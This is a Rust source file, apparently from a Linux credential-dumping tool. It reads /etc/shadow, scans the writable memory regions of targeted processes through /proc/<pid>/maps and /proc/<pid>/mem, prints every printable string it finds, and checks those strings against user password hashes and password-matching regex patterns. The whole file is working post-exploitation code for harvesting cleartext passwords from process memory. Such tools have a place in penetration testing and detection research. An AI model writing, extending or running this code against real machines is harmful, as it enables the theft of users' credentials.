
use std::{
    error::Error,
    fs::File,
    
    io::{BufRead, BufReader, Read, Seek, SeekFrom},
};

use regex::{Regex, RegexSet};


use crate::{
    target::{Target},
    user::*,
};

pub fn process_targets(targets: &Vec<Target>) {
    if let Some(users) = get_users() {
        for target in targets {
            for pid in &target.pids {
                println!("Processing {} {}", target.name, pid);
                
                let mem_res = process_memory(*pid, &users, targets);
                match mem_res {
                    Ok(()) => (),
                    Err(err) => println!("{}", err),
                }
            }
        }
    } else {
        println!("[!!!]Failed to process /etc/shadow");
    }
}

pub fn process_memory(pid: i32, users: &Vec<User>, targets: &Vec<Target>) -> Result<(), String> {

    let map_path = format!("/proc/{}/maps", pid);
    let mem_path = format!("/proc/{}/mem", pid);

    let map_file = File::open(&map_path).map_err(|e| format!("Cannot open {}: {}", map_path, e))?;
    let map_reader = BufReader::new(map_file);

    let mem_file = File::open(&mem_path).map_err(|e| format!("Cannot open {}: {}", mem_path, e))?;
    let mut mem_reader = mem_file;

    for line in map_reader.lines() {
        let line = line.map_err(|e| format!("Error reading maps line: {}", e))?;

        if line.chars().nth(line.len() - 2).unwrap_or(' ') == ' ' {
            continue;
        }

        let re = Regex::new(r"(?P<start>[a-z0-9]*)-(?P<end>[a-z0-9]*) (?P<attrs>[a-z-]*)").unwrap();
        let Some(res) = re.captures(&line) else {
            continue;
        };
        let start = usize::from_str_radix(&res["start"], 16).unwrap();
        let end = usize::from_str_radix(&res["end"], 16).unwrap();

        let attrs = &res["attrs"];

        if !attrs.contains("rw") {
            continue;
        }
        process_region(start, end, &mut mem_reader, users, targets).map_err(|e| e.to_string())?;
    }

    Ok(())
}

pub fn process_region(
    start: usize,
    end: usize,
    mem_file: &mut File,
    users: &Vec<User>,
    targets: &Vec<Target>
) -> Result<(), Box<dyn Error>> {
    let size = end - start;
    if size == 0 {
        return Ok(());
    }
    let mut buffer = vec![0u8; size];

    mem_file.seek(SeekFrom::Start(start as u64))?;
    let bytes_read = mem_file.read(&mut buffer)?;

    println!(
        "Read {} bytes from region {:#x}-{:#x}",
        bytes_read, start, end
    );

    
    let min_string_len = 6;
    let mut current_string = String::new();
    for &byte in &buffer {
        if byte.is_ascii_graphic() || byte == b' ' {
            current_string.push(byte as char);
        } else {
            if current_string.len() >= min_string_len {
                println!("Extracted string: {}", current_string);

                check_for_user_hash(users, current_string.clone());
                for target in targets{
                    check_for_potential_password(target.patterns.clone(), current_string.clone());
                }
            }
            current_string.clear();
        }
    }
    

    Ok(())
}

fn check_for_potential_password(needles: Vec<String>, line: String){
    let set = RegexSet::new(needles).unwrap();

    let matches: Vec<_> = set.matches(&line).into_iter().collect();

    if matches.len() > 0{
        println!("[+]FOUND {} MATCHES", matches.len())
    }
    else{
        //println!("[-]FOUND NOTHING");
    }

}